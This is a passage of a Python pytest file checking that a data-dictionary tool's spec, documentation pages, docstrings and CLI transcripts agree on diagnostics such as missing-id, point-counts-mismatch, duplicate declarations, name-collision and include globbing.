        assert "empty.ddd.json#" + kind + ": info[empty-vocabulary]" in capsys.readouterr().err
        said = flattened(PAGES[f"docs/file_formats/{page}.rst"])
        assert "loads, reported as ``empty-vocabulary``" in said

    TRANSCRIPTS: ClassVar[dict[str, list[str]]] = {
        "docs/faq.rst": ["1 error, 2 infos", "1 error, 2 infos", "3 errors, 3 infos"],
        "docs/file_formats/component.rst": [
            "1 error, 1 info",
            "1 error, 2 infos",
            "1 warning, 1 info",
        ],
        "docs/file_formats/constants.rst": ["1 error, 1 info", "1 error, 1 info"],
        "docs/file_formats/conversions.rst": ["1 error, 1 warning, 2 infos", "1 error, 2 infos"],
        "docs/file_formats/project.rst": ["1 info", "2 infos"],
        "docs/file_formats/sections.rst": [
            "1 error, 3 infos",
            "1 error, 3 infos",
            "1 error, 3 infos",
            "1 warning, 3 infos",
        ],
        "docs/file_formats/types.rst": [
            "1 error, 1 info",
            "1 error, 1 info",
            "2 errors, 1 info",
            "2 errors, 2 infos",
        ],
        "docs/file_formats/units.rst": ["1 error, 1 info"],
        "docs/file_formats/variable_definition.rst": [
            "1 error, 2 infos",
            "1 error, 3 infos",
            "1 warning, 2 infos",
            "2 errors, 1 warning, 3 infos",
            "2 errors, 2 infos",
            "2 errors, 3 infos",
            "2 errors, 3 infos",
        ],
    }
    """The summary line of each transcript a page shows of a project nobody ships, which holds a
    producing declaration with no ``id``: each is one run against a scratch project, and prints
    ``info[missing-id]`` for it."""

    @staticmethod
    def blocks_with_a_missing_id(text: str) -> list[list[str]]:
        lines = text.split("\n")
        found = []
        for number, line in enumerate(lines):
            if not line.lstrip().startswith("$ ddd check"):
                continue
            block = []
            for following in lines[number + 1 :]:
                if not following.strip() or following.lstrip().startswith("$ "):
                    break
                block.append(following.strip())
            if any("info[missing-id]" in shown for shown in block):
                found.append(block)
        return found

    def test_each_transcript_of_an_unshipped_project_shows_the_info_it_gets(self) -> None:
        for page, summaries in self.TRANSCRIPTS.items():
            blocks = self.blocks_with_a_missing_id(PAGES[page])
            assert sorted(block[-1] for block in blocks) == sorted(summaries), page
            for block in blocks:
                counted = {
                    word: sum(f": {word}[" in shown for shown in block)
                    for word in ("error", "warning", "info")
                }
                parts = [f"{n} {word}{'' if n == 1 else 's'}" for word, n in counted.items() if n]
                assert block[-1] == ", ".join(parts), (page, block)

    def test_the_faq_says_the_device_it_describes_has_producers_that_carry_an_id(self) -> None:
        """The described project is no one's to copy, so its clean transcripts say why they are."""
        faq = PAGES["docs/faq.rst"]
        note = (
            "The ``device.ddd.json`` of these transcripts is a project whose producers carry an "
            "``id``, so no ``missing-id`` info is shown."
        )
        assert flattened(faq).count(note) == 3
        described = [
            line for line in faq.splitlines() if line.lstrip().startswith("$ ddd check device.")
        ]
        assert len(described) == 4
        assert "info[missing-id]" not in "".join(
            block for block in re.split(r"\n\n", faq) if "$ ddd check device." in block
        )

    def test_a_project_holding_one_producing_declaration_with_no_id_says_so(
        self, tmp_path: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        definition = _measurement(name="Shared")
        interface = [{"scope": "local", "definition": definition}]
        (tmp_path / "common.ddd.json").write_text(
            json.dumps({"component": {"name": "Common", "interface": interface}}), encoding="utf-8"
        )
        (tmp_path / "top.ddd.json").write_text(
            json.dumps({"project": {"name": "Top", "includes": ["common.ddd.json"]}}),
            encoding="utf-8",
        )
        assert main(["check", str(tmp_path / "top.ddd.json")]) == EXIT_OK
        said = capsys.readouterr().err.splitlines()
        assert said[-1] == "1 info"
        assert "ok:" not in "".join(said)


class TestEveryHomeSaysWhichTablesThePointCountsCheckCompares:
    """7:M3: ``point-counts-mismatch`` compares only a table and an axis that each have a producer
    in the run, so a component read alone is not told that a producer it was not shown disagrees
    with it. The claim is ``test_point_counts.py``'s, both ways round."""

    def test_spec_4_says_it_is_none_of_the_checks_held_back(self) -> None:
        assert (
            "`point-counts-mismatch` is not one of them: it compares only a table and an axis "
            "that each have a producer in the run, so what a run was not shown has no say in it."
        ) in flattened(SPEC)

    def test_spec_4_says_it_in_the_checks_entry(self) -> None:
        entry = flattened(SPEC.split("- `point-counts-mismatch`:")[1].split("\n- `")[0])
        assert (
            "Only a table and an axis that each have a producer in the run are compared: one that "
            "has none, such as an axis or a curve a component read alone reads from another, "
            "resolves to the default because nothing in the run states another, not because "
            "anybody chose it."
        ) in entry

    def test_the_check_reference_says_it(self) -> None:
        row = CONSISTENCY_CHECKS.split("* - ``point-counts-mismatch``")[1].split("\n   * - ")[0]
        assert (
            "Only a table and an axis that each have a producer in the run are compared, so a "
            "component checked alone is not told that a producer it was not shown disagrees with "
            "it: what it reads from another component resolves to the default because nothing in "
            "the run states another."
        ) in flattened(row)

    def test_the_data_dictionary_page_says_it(self) -> None:
        assert (
            "``point-counts-mismatch`` warns when a curve or a map resolves to one convention and "
            "one of its axes to the other, where the run holds a producer of both."
        ) in flattened(PAGES["docs/data_dictionary.rst"])

    def test_the_check_says_it(self) -> None:
        assert (
            "Only a table and an axis that both have a producer in this run are compared. One "
            "that has none resolves to the default because nothing in the run states another, "
            "not because anybody chose it: a component read alone, reading an axis or a curve "
            "another component produces, would otherwise be told that the producer it was not "
            "shown disagrees with it."
        ) in flattened(_Analysis._check_point_counts.__doc__ or "")


class TestEveryHomeSaysAProjectRootUnderStandaloneKeepsTheTrace:
    """7:M4: a project root under ``--standalone`` keeps the nine held back and is no component
    read alone, so a declaration one of them drops is ``incomplete-project``. The claim is
    ``test_cli.py``'s ``TestStandalone``, both roots over one component."""

    def test_spec_4_says_it(self) -> None:
        after = SPEC.split("`incomplete-project` is not one of them")[1]
        paragraph = flattened(after.split("\n\n")[0])
        for claim in (
            "a run that holds them back for a component read alone weighs the cause instead",
            "A project root under `--standalone` keeps the nine held back and is no component "
            "read alone: it was handed every file it lists, so a declaration one of the nine "
            "drops there is `incomplete-project`.",
        ):
            assert claim in paragraph, claim

    def test_spec_7_says_it(self) -> None:
        assert (
            "Given a project root, `--standalone` holds the same checks back project-wide, which "
            "is rarely wanted, and a declaration one of them drops is `incomplete-project` all "
            "the same, the run having been handed every file the project lists "
            "([section 4](#4-consistency-checks))."
        ) in flattened(SPEC)

    def test_the_check_reference_says_it(self) -> None:
        page = flattened(CONSISTENCY_CHECKS)
        for claim in (
            "Of a component checked alone, a declaration one of the nine drops is left out of the "
            "dictionary in silence as well,",
            "Given a project root, the flag holds the nine back all the same and keeps that trace "
            "for them: the run was handed every file the project lists, so what no file declares "
            "is missing from the project. The trace stays as well for the other cause it has,",
        ):
            assert claim in page, claim

    def test_the_analysis_says_it(self) -> None:
        assert (
            "A project root read under the same floor is no component read alone: "
            "``--standalone`` holds the checks back for the whole project, and the run was handed "
            "every file the project lists, so what a declaration names and no file declares is "
            "missing from the project rather than from the run. A declaration dropped for it is "
            "an omission there, and is said."
        ) in flattened(_Analysis._silenced_by_construction.__doc__ or "")

    def test_the_policy_says_it(self) -> None:
        said = flattened(inspect.getsource(SeverityPolicy))
        for claim in (
            "Whether this run reads under the floor of ``--standalone``, which holds back the "
            "checks that need every component (:meth:`resolve`).",
            "Only a run handed one component is that reason: a project root read under the floor "
            "was handed every file it lists, and the analysis tells the two apart by the root it "
            "reads.",
        ):
            assert claim in said, claim
        assert "Whether this run was handed one component rather than" not in said

    def test_the_registry_says_it_beside_incomplete_project(self) -> None:
        """The comment above the check's entry, its markers read away."""
        source = Path(inspect.getsourcefile(SeverityPolicy) or "").read_text(encoding="utf-8")
        said = flattened(re.sub(r"^\s*# ?", "", source, flags=re.MULTILINE))
        assert (
            "What is left is a declaration a caller's own ``-W`` took out of the dictionary, which "
            "is as true of a component read alone as of a whole project, and one those checks drop "
            "from a project root under ``--standalone``, a run handed every file the project "
            "lists."
        ) in said


SCALAR = {"type": "scalar", "datatype": "uint16", "conversion": {"kind": "identity"}}
"""A scalar type's entry but its name, for the duplicates the pages describe."""

DUPLICATE_TRANSCRIPTS = {
    "docs/file_formats/types.rst": (
        "project.ddd.json",
        {
            "project.ddd.json": {"project": {"name": "P", "includes": ["types.ddd.json"]}},
            "types.ddd.json": {"types": [{**SCALAR, "name": "Temperature_t"}]},
            "shared.ddd.json": {"types": [{**SCALAR, "name": "Temperature_t"}]},
        },
    ),
    "docs/file_formats/component.rst": (
        "project.ddd.json",
        {
            "project.ddd.json": {"project": {"name": "P", "includes": ["shared.ddd.json"]}},
            "shared.ddd.json": {"types": [{**SCALAR, "name": "Torque_t"}]},
            "pump.ddd.json": {
                "component": {
                    "name": "Pump",
                    "interface": [],
                    "types": [{**SCALAR, "name": "Torque_t"}],
                }
            },
        },
    ),
    "docs/file_formats/project.rst": (
        "project.ddd.json",
        {
            "project.ddd.json": {"project": {"name": "P", "includes": ["second.ddd.json"]}},
            "first.ddd.json": {"component": {"name": "Sensing", "interface": []}},
            "second.ddd.json": {
                "component": {
                    "name": "Sensing",
                    "interface": [{"scope": "output", "definition": _measurement(name="Speed")}],
                }
            },
        },
    ),
    "docs/file_formats/constants.rst": (
        "p.ddd.json",
        {
            "p.ddd.json": {"project": {"name": "P", "includes": ["two.ddd.json"]}},
            "one.ddd.json": {"constants": [{"name": "PRESSURE_CELLS", "value": 8}]},
            "two.ddd.json": {"constants": [{"name": "PRESSURE_CELLS", "value": 8}]},
        },
    ),
    "docs/file_formats/units.rst": (
        "p.ddd.json",
        {
            "p.ddd.json": {"project": {"name": "P", "includes": ["two.ddd.json"]}},
            "one.ddd.json": {"units": ["Nm"]},
            "two.ddd.json": {"units": ["Nm"]},
        },
    ),
}
"""Each page's duplicate, as its transcript describes the files, the project listing the file
dropped first: the second file it lists, the one kept, is added by the test."""


class TestEveryHomeSaysWhichDeclarationOfADuplicateIsKept:
    """7:M5 and decision 7.3: of a name declared twice, the declaration kept is the one whose
    file's path sorts first by code point, the earlier of two in one file; the one dropped is the
    finding, with a note at the one kept and one naming what went, and relaxed to ``ignore`` each
    declaration dropped is ``incomplete-project``. The claims are ``test_loading.py``'s
    ``TestARelaxedDuplicateKeepsTheSameDeclarationInEitherOrder``, in both include orders."""

    @pytest.mark.parametrize("page", sorted(DUPLICATE_TRANSCRIPTS))
    def test_each_pages_transcript_is_what_the_tool_prints(
        self,
        page: str,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
        capsys: pytest.CaptureFixture[str],
    ) -> None:
        """Run with the file dropped read first, the other order than the one a reader assumes,
        so that the note at the declaration kept is the rule's and not the walk's."""
        root, files = DUPLICATE_TRANSCRIPTS[page]
        listed = files[root]["project"]["includes"]
        kept = next(name for name in files if name not in (root, *listed))
        written = {**files, root: {"project": {"name": "P", "includes": [*listed, kept]}}}
        for name, document in written.items():
            (tmp_path / name).write_text(json.dumps(document), encoding="utf-8")
        monkeypatch.chdir(tmp_path)
        assert main(["check", root]) == 1
        printed = capsys.readouterr().err.splitlines()
        assert "\n".join(f"   {line}" for line in printed) in PAGES[page]

    def test_spec_3_says_it_of_each_vocabulary(self) -> None:
        said = flattened(SPEC)
        for noun, start in (
            ("section", "A section is declared exactly once: every declaration but the one kept"),
            ("unit", "A unit is declared exactly once: every declaration but the one kept"),
            (
                "constant",
                "A constant is declared exactly once: every declaration of its name but the one "
                "kept",
            ),
        ):
            assert (
                f"{start} ([section 4](#4-consistency-checks)), whether it appears in the same "
                f"file or in another, is `duplicate-{noun}`, with a note at the one kept."
            ) in said, noun

    def test_spec_4_says_it(self) -> None:
        said = flattened(SPEC)
        for claim in (
            "A name the files declare more than once - a component by two files, or a type, a "
            "unit, a section, a constant or a raster by two entries - is `duplicate-component`, "
            "`duplicate-type`, `duplicate-unit`, `duplicate-section`, `duplicate-constant` or "
            "`duplicate-raster`, reported by the first stage, and whatever its severity, one "
            "declaration of the name is kept: the one in the file whose resolved path sorts first "
            "by code point, and of two in one file the one written first, so that the order the "
            "includes are read in decides nothing.",
            "Each other declaration is dropped and is the finding, with a note at the one kept and "
            "a note naming what was dropped, for a component everything its file declares.",
            "Relaxed to `ignore`, each declaration dropped is `incomplete-project` instead: an "
            "entry of a vocabulary, and each declaration, type and constant of a component.",
            "A declaration the loader drops as the duplicate of another is one too, said where it "
            "is written: an entry of a vocabulary, which the message says is dropped for the one "
            "kept, and each declaration, type and constant of a component dropped.",
            "Of those, the message says that one the component kept declares too is dropped for "
            "that one, which the dictionary carries, that a declaration the component kept lacks "
            "is not in the data dictionary, and that a type or a constant it lacks goes with its "
            "component.",
        ):
            assert claim in said, claim

    def test_the_check_reference_says_it(self) -> None:
        said = flattened(CONSISTENCY_CHECKS)
        for claim in (
            "of a component, a type or a unit declared twice, the declaration whose file's path "
            "sorts first by code point stands, the earlier of two in one file, whichever is read "
            "first, and the other is read and dropped, the finding naming what went;",
            "so the declaration whose file's path sorts later by code point is refused rather than "
            "allowed to win, whichever is read first.",
            "A declaration dropped as the duplicate of another, its ``duplicate-*`` relaxed to "
            "``ignore``, is one as well: an entry of a vocabulary dropped for the one kept, and "
            "each declaration, type and constant of a component dropped.",
            "Only a declaration the component kept lacks is said to be missing from the "
            "dictionary; one it declares too is said to be dropped for that one.",
        ):
            assert claim in said, claim
        assert "the first one standing" not in said

    def test_the_file_format_pages_say_it(self) -> None:
        for page, claim in (
            (
                "docs/file_formats/types.rst",
                "so the declaration whose file's path sorts later by code point is refused rather "
                "than allowed to win, whichever is read first.",
            ),
            (
                "docs/file_formats/component.rst",
                "A name declared twice is refused wherever each declaration lives, embedded or "
                "standalone: the one whose file's path sorts first by code point is kept, "
                "whichever is read first, and the other is the finding, with a note at the one "
                "kept:",
            ),
            (
                "docs/file_formats/project.rst",
                "Of ``first.ddd.json`` and ``second.ddd.json``, each declaring a component "
                "``Sensing``, the one whose path sorts first by code point is kept, whichever is "
                "read first, and the finding names what the other declared, here one measurement:",
            ),
        ):
            assert claim in flattened(PAGES[page]), page

    LOADER = flattened(
        re.sub(
            r"^\s*# ?",
            "",
            Path(loading_module.__file__ or "").read_text(encoding="utf-8"),
            flags=re.MULTILINE,
        )
    )
    """The loader's source, its comments read as prose: the marker of each of their lines gone."""
    TYPES_MODEL = flattened(
        (Path(loading_module.__file__ or "").parent / "models" / "types.py").read_text(
            encoding="utf-8"
        )
    )

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    def test_the_settlement_says_what_it_keeps_and_when(self) -> None:
        loader = loading_module._Loader
        settle = self.said(loader._settle.__doc__)
        for claim in (
            "Keep one declaration of each name declared more than once, and report every other.",
            "Once the tree is read rather than as each file is, so that the one kept is a property "
            "of the files and not of the order the includes are read in: of the declarations of a "
            "name, it is the one in the file whose resolved path sorts first by code point, and of "
            "two in one file the one written first (:func:`_written_order`).",
            "Each other is dropped, whatever its ``duplicate-<noun>`` is reported as "
            "(:meth:`_drop`).",
            "The components go first: one dropped takes the types and constants it declares with "
            "it, and only those of the components kept join the vocabularies "
            "(:meth:`_register_embedded`).",
        ):
            assert claim in settle, claim
        kept = self.said(loader._kept.__doc__)
        for claim in (
            "The declaration kept of each name, by name, each other dropped (:meth:`_drop`).",
            "``held`` names what a declaration's file holds that goes with it, a component's "
            "declarations; an entry of a vocabulary holds nothing more.",
            "The names are weighed in sorted order, so that the findings are filed alike whichever "
            "order the files were read in.",
        ):
            assert claim in kept, claim
        drop = self.said(loader._drop.__doc__)
        for claim in (
            "Report a declaration dropped for the one kept of its name, and what went with it.",
            "At the declaration dropped, with a note at the one kept and a note naming what goes: "
            "the declaration itself, and with a component everything its file declares (the "
            "first of ``held``, the second being what the component kept declares).",
            "Relaxed to ``ignore``, that finding is not seen, so what it would have named is "
            "``incomplete-project`` instead, as a declaration the analysis drops for a cause "
            "relaxed to ``ignore`` is: the entry itself, or each declaration the component's file "
            "holds, each worded by what holds of it (:func:`_traced`) and noted at what the "
            "component kept declares of its name, else at the component kept.",
        ):
            assert claim in drop, claim

    def test_what_the_loader_gathers_says_what_it_is_for(self) -> None:
        for claim in (
            "Every component read, in the order read; once the tree is read, the ones kept "
            "(:meth:`_settle`).",
            "Every entry each vocabulary is declared with, in the order read, a name declared "
            "twice among them twice: once the tree is read, :meth:`_settle` keeps one of each "
            "name in the registries below.",
            "``units`` keeps one declaration of a spelling, the one the duplicate rule keeps, "
            "which is all the check against the vocabulary needs;",
        ):
            assert claim in self.LOADER, claim
        embedded = self.said(loading_module._Loader._register_embedded.__doc__)
        for claim in (
            "Declare the types and constants a component kept declares inline.",
            "Beside the entries of the vocabulary files, so that a name declared twice is weighed "
            "by the one duplicate rule wherever each declaration lives - embedded against "
            "embedded, embedded against a vocabulary file, either way round (:meth:`_settle`).",
        ):
            assert claim in embedded, claim
        vocabulary = self.said(loading_module._Loader._load_vocabulary.__doc__)
        for claim in (
            "Read one vocabulary file and add each entry it declares to ``declared``.",
            "The one shape behind the vocabulary loaders below: validate the file and wrap every "
            "entry together with where it was declared.",
            "A name two entries declare is weighed once the tree is read (:meth:`_settle`), so "
            "that which of them stands does not depend on the order the files are read in.",
        ):
            assert claim in vocabulary, claim

    def test_each_vocabulary_loader_says_which_declaration_stands(self) -> None:
        loader = loading_module._Loader
        for method, claims in (
            (
                loader._load_types,
                (
                    "Read a type description and declare what it holds.",
                    "A type is declared under its name, and of two files declaring ``Engine_t`` "
                    "the one whose path sorts first keeps it, the other refused rather than "
                    "quietly winning or losing: which of two layouts the generated c gets is not "
                    "something an include order should decide.",
                ),
            ),
            (
                loader._load_units,
                (
                    "Read a unit vocabulary and declare what it holds.",
                    "A unit is declared under its spelling, and a second declaration of ``Nm`` is "
                    "refused rather than merged:",
                    "Each entry is kept among :attr:`Workspace.unit_entries`, the one refused too, "
                    "since a rename rewrites it, and the file among :attr:`Workspace.units_files`, "
                    "whatever it declares.",
                ),
            ),
            (
                loader._load_sections,
                (
                    "Read a section description and declare what it holds.",
                    "A section is declared under its name, and a second declaration of ``.calib`` "
                    "is refused rather than merged:",
                ),
            ),
            (
                loader._load_rasters,
                (
                    "Read a raster description and declare what it holds.",
                    "A raster is declared under its name, and a second declaration of ``10ms`` is "
                    "refused rather than merged, because the two would carry different event "
                    "numbers; the one kept is the one whose file's path sorts first, never the one "
                    "that loaded first.",
                ),
            ),
            (
                loader._load_constants,
                (
                    "Read a constant vocabulary and declare what it holds.",
                    "A constant is declared under its name, and a second declaration of "
                    "``PRESSURE_CELLS`` is refused rather than merged:",
                ),
            ),
        ):
            said = self.said(method.__doc__)
            for claim in claims:
                assert claim in said, claim

    def test_the_helpers_say_what_they_answer(self) -> None:
        for helper, claim in (
            (
                loading_module._written_order,
                "Where a declaration stands among those of its name, by where it is written "
                "(:func:`keeping_order`).",
            ),
            (
                loading_module._Held,
                "A declaration a component's file holds, which goes where the component is "
                "dropped.",
            ),
            (
                loading_module._held,
                "What a component's file declares, as the file writes it: its declarations, then "
                "the types and the constants it declares inline.",
            ),
            (
                loading_module._listed,
                "``the declarations of 'Y' and 'Z', the type 'Speed_t' and the constant 'N'``.",
            ),
            (loading_module._and, "``A``, ``A and B``, ``A, B and C``."),
        ):
            assert claim in self.said(helper.__doc__), claim
        for claim in (
            "``declaration``, ``type`` or ``constant``: the list of the component holding it.",
            "How :func:`_listed` names one, and more than one, of each kind of :class:`_Held`.",
        ):
            assert claim in self.LOADER, claim
        assert "How ``incomplete-project`` names it" not in self.LOADER

    def test_the_keeping_order_says_what_it_is_and_who_shares_it(self) -> None:
        said = self.said(loading_module.keeping_order.__doc__)
        for claim in (
            "Where a declaration written at ``pointer`` of the file ``path`` stands among those of "
            "its name, the first being the one the loader keeps: by the path as text, in code "
            "point order, then by the pointer, an index read as the number it is "
            "(:func:`~ddd.diagnostics.index_order`).",
            "Public so that what describes a name by one of its declarations - the Units tab of "
            "``ddd gui`` (:func:`ddd.project_units.description_of`) - names the one the loader "
            "kept.",
        ):
            assert claim in said, claim
        assert (
            "What the vocabulary says ``unit`` means: the description of the entry the loader "
            "keeps of those listing it, the first by :func:`~ddd.loading.keeping_order` rather "
            "than the first read, read from its file;"
        ) in self.said(project_units_module.description_of.__doc__)

    def test_the_trace_of_a_component_dropped_says_only_what_holds(self) -> None:
        said = self.said(loading_module._traced.__doc__)
        for claim in (
            "What ``incomplete-project`` says of a declaration ``entry`` dropped with "
            "``component``, the duplicate's ``check`` relaxed to ``ignore``: only what holds of "
            "it.",
            "One the component kept declares too is dropped for that one, which the data "
            "dictionary carries; only a declaration the component kept lacks is not in the data "
            "dictionary; and a type or a constant it lacks goes with its component, which says "
            "nothing of a file of the project declaring it as well.",
            '"A declaration", not "this", where the component kept declares it too: the '
            "language server shows the finding at that one as well (``_mirrors``).",
        ):
            assert claim in said, claim

    def test_the_types_model_says_where_its_note_is(self) -> None:
        assert (
            "that is ``duplicate-type``, reported with a note at the declaration kept."
        ) in self.TYPES_MODEL


def _name_collision_reason_homes() -> dict[str, str]:
    """Each home of the reason ``name-collision`` gives for a type's name beside a variable's or
    a constant's, flattened, a comment's markers taken out."""
    return {
        "the check": flattened(_Analysis._check_type_name_collisions.__doc__ or ""),
        "the constants' check": flattened(_Analysis._check_constant_collisions.__doc__ or ""),
        "the kind of a type": flattened(analysis_module._type_held.__doc__ or ""),
        "the analysis": re.sub(r" # ", " ", flattened(inspect.getsource(analysis_module))),
        "SPEC 4": flattened(SPEC.split("- `name-collision`:")[1].split("\n- `")[0]),
        "the reference row": flattened(
            CONSISTENCY_CHECKS.split("* - ``name-collision``")[1].split("\n   * - ")[0]
        ),
        "the registry": CHECKS["name-collision"].description,
        "the types page": flattened(PAGES["docs/file_formats/types.rst"]),
    }


class TestOneTrueReasonForATypesNameBesideAVariablesOrAConstants:
    """7:M15: a variable or a constant named like a declared type is refused for the reason that
    holds of the type - c's for a structure and an external type, DDD's own for a scalar type,
    whose name no generated file holds - in every home that gives one; none says a template
    renders a scalar type's name, which is given to no template and to no backend."""

    @pytest.mark.parametrize(
        ("home", "claim"),
        [
            (
                "the check",
                "The shipped types header makes a structure's name a typedef name, and an external "
                "type's header declares its own, either of them in the namespace c keeps the "
                "variables in at file scope: the argument the enum names already go through.",
            ),
            (
                "the check",
                "No generated file holds a scalar type's name, and a variable sharing it is "
                "refused by a rule of DDD's own, which keeps a project's types in one namespace "
                "with its variables and its constants.",
            ),
            (
                "the check",
                "The finding names the kind of the type and the reason that holds of it "
                "(:func:`_type_held`).",
            ),
            (
                "the constants' check",
                "A declared constant cannot share a name with anything else the headers declare, "
                "nor with a scalar type.",
            ),
            (
                "the constants' check",
                "Of the types, a scalar type is the one no header declares, and it is kept from a "
                "constant by DDD's own rule, as from a variable (:data:`_DDDS_OWN_NAMESPACE`).",
            ),
            (
                "the kind of a type",
                "A declared type's kind, as ``name-collision`` names it, and what declares its "
                "name in the generated c: the shipped types header a structure's, as a typedef, "
                "and its own header an external type's; ``None`` for a scalar type, whose name "
                "no generated file holds (:data:`_DDDS_OWN_NAMESPACE`).",
            ),
            (
                "the analysis",
                '"""Why ``name-collision`` refuses a variable or a constant named like a scalar '
                "type: no c is written of the type, so the reason is DDD's, as a double "
                'underscore\'s is."""',
            ),
            (
                "the analysis",
                "A structure is a typedef at file scope. No generated file holds a scalar type's "
                "name, so it is held, as a member's is, to what c reserves wherever a name is "
                "written.",
            ),
            (
                "SPEC 4",
                "or a system, keeps, or a scalar type is named like a data object or a declared "
                "constant. Exactly these pairs are compared:",
            ),
            (
                "SPEC 4",
                "Of a declared type, the shipped types header makes a structure's name a typedef "
                "name and an external type's header declares its own, while no generated file "
                "holds a scalar type's name: a data object or a constant named like one is refused "
                "by a rule of DDD's own, which keeps a project's types in one namespace with its "
                "data objects and its constants.",
            ),
            (
                "the reference row",
                "or a system, keeps, or a scalar type is named like a variable or a constant: an "
                "enumerator and a variable,",
            ),
            (
                "the reference row",
                "(the shipped types header makes an enum's and a structure's name a typedef name, "
                "and an external type's header declares its own, in the same file scope namespace "
                "as the variables; no generated file holds a scalar type's name, and a rule of "
                "DDD's own keeps a project's types in one namespace with its variables and its "
                "constants)",
            ),
            (
                "the reference row",
                "(the constant reaches the generated code as an identifier of its own, in that "
                "same namespace, and the same rule of DDD's keeps a scalar type's name from it)",
            ),
            (
                "the registry",
                "file name, a scalar type is named like a variable or a constant, or a generated",
            ),
            (
                "the types page",
                "a type name and a variable name are the same. The shipped types header makes a "
                "structure's name a typedef name, and an external type's header declares its own, "
                "which C keeps at file scope in the same namespace as the variables,",
            ),
            (
                "the types page",
                "No generated file holds a scalar type's name, and a variable of its name is "
                "refused by a rule of DDD's own, which keeps a project's types in one namespace "
                "with its variables and its constants.",
            ),
            (
                "the types page",
                "error[name-collision]: 'Sample_t' is declared as a variable and is also the name "
                "of a structure; the shipped types header makes that a typedef name, which c keeps "
                "in the same namespace as the variable",
            ),
        ],
    )
    def test_each_home_gives_the_reason_that_holds(self, home: str, claim: str) -> None:
        assert claim in _name_collision_reason_homes()[home]

    @pytest.mark.parametrize(
        "home",
        ["the check", "the analysis", "SPEC 4", "the reference row", "the types page"],
    )
    def test_no_home_says_a_template_renders_a_types_name(self, home: str) -> None:
        said = _name_collision_reason_homes()[home]
        assert "template renders a type's name" not in said
        assert "template renders a scalar type's name" not in said
        assert "renders every declared type's name" not in said
        assert "though a template renders" not in said


class TestTheSmallSentencesOfPass7:
    """7:M11 and 7:M15, and branch 6's entry on a member stating ``export: false``: each
    sentence says what the code does, in every home that has it."""

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    def test_local_conflict_names_a_reference_by_what_another_component_produces(self) -> None:
        spec = self.said(SPEC.split("- `local-conflict`:")[1].split("\n- `")[0])
        assert "by a curve, map or axis that another component produces." in spec
        assert "another component declares" not in spec
        row = self.said(CONSISTENCY_CHECKS.split("* - ``local-conflict``")[1].split("\n   * - ")[0])
        assert "a curve, map or axis that another component produces and that names it as its" in (
            row
        )
        assert "A curve another component only reads, which names the axis of the" in row
        assert "component that produces it, is no conflict, or it could have no reader" in row

    def test_the_registry_says_the_plugin_is_not_among_the_candidates(self) -> None:
        said = "a compared dictionary records a plugin that is not among the candidate's, so that"
        assert CHECKS["missing-plugin"].description.startswith(said)
        assert "this run has not loaded" not in CHECKS["missing-plugin"].description

    def test_the_spec_says_missing_plugin_of_a_plugin_not_among_the_candidates(self) -> None:
        spec = self.said(SPEC)
        assert (
            "a compared dictionary recording a plugin that is not among the candidate's plugins "
            "is `missing-plugin`"
        ) in spec
        assert "recording a plugin the run has not loaded" not in spec

    def test_the_comparing_page_example_carries_the_point_counts_every_dump_has(self) -> None:
        block = COMPARING_DELIVERIES.split(".. code-block:: json\n", 1)[1]
        example = json.loads(textwrap.dedent(block.split("\n\n", 1)[0]))
        keys = list(example)
        assert "point_counts" in keys
        assert keys.index("point_counts") == keys.index("raster") + 1
        assert keys[keys.index("raster") + 2] == "volatile"

    def test_a_member_stating_export_false_is_always_skipped(self) -> None:
        row = self.said(CONSISTENCY_CHECKS.split("* - ``a2l-keyword``")[1].split("\n   * - ")[0])
        assert (
            "an object that states ``export: false`` for the a2l is skipped, unless an exported "
            "object names it, an axis under an exported curve or a measurement an exported axis "
            "names as its ``input``, and is held then; a member that states it is always "
            "skipped, since nothing names a member from outside."
        ) in row
        assert "an object or a member that states ``export: false``" not in row


class TestADoubleStarNamesDirectoriesAlone:
    """What each home says of ``**`` in an include and of the order ``ddd sources`` lists in."""

    def test_spec_says_a_trailing_double_star_names_no_file(self) -> None:
        text = flattened(SPEC)
        assert (
            "`**`, which **shall** be a whole path component, matches directories recursively, "
            "on every Python: an entry ending in `**` names no file and is `include-empty`, and "
            "one holding `**` among other characters, `components/**.ddd.json`, is a pattern the "
            "tool cannot expand, which counts as matching nothing. `**/*.ddd.json` reaches every "
            "depth."
        ) in text

    def test_the_page_says_the_same(self) -> None:
        page = flattened(PAGES["docs/file_formats/project.rst"])
        assert (
            "A ``**`` is a whole path component, and it names directories: ``**/*.ddd.json`` "
            "reaches every depth, an entry ending in ``**`` matches no file "
            "(``include-empty``), and one holding it among other characters, such as "
            "``components/**.ddd.json``, cannot be expanded (``include-empty`` too), on every "
            "Python."
        ) in page

    def test_spec_says_sources_are_sorted_by_code_point(self) -> None:
        assert (
            "(`ddd sources`, one absolute POSIX path per line, sorted by code point of that "
            "spelling as the matches of an `includes` entry are, which lets a build system"
        ) in flattened(SPEC)

    def test_the_docstrings_say_what_the_loader_reads_and_sorts_by(self) -> None:
        sources = flattened(loading_module.Workspace.sources.__doc__ or "")
        assert (
            "Sorted by code point of the POSIX spelling, as the matches of an include are, "
            "rather than as the platform compares a path."
        ) in sources
        expanded = flattened(loading_module.expand_include.__doc__ or "")
        assert (
            "A ``**`` is a whole path component and names directories, so an entry ending in "
            "one names no file, and one that holds it among other characters is refused with "
            "``ValueError``, on every python."
        ) in expanded
        assert "or a pattern the loader or pathlib refuses" in flattened(
            loading_module.included_files.__doc__ or ""
        )
        assert "or one the loader or pathlib refuses" in flattened(_files_of.__doc__ or "")
        navigation = flattened(navigation_module._files.__doc__ or "")
        assert "Read by the loader's own rule" in navigation
        assert "to the files the loader includes and to no other" in navigation

    def test_the_page_says_the_listing_of_sources_is_sorted_by_code_point(self) -> None:
        page = flattened(PAGES["docs/file_formats/project.rst"])
        assert "one absolute path per line, sorted by code point and without duplicates" in page


class TestTheSmallSentencesOfPass18:
    """18:M8: each sentence of the dictionary's contract and of the analysis says what the code
    does, and a parameter only passed on is gone."""

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    def test_a_dictionary_member_states_one_storage_and_the_validator_says_which_pairs(
        self,
    ) -> None:
        member = self.said(ResolvedMember.__doc__)
        assert "Exactly one of ``datatype``, ``type`` and ``external`` is stated" in member
        validator = self.said(ResolvedMember._a_member_states_one_storage.__doc__)
        assert (
            "A member is spelled exactly one way - a base datatype, a structure, or an external "
            "type - so two of the three stated at once, or a header without the name it defines, "
            "is a document contradicting itself."
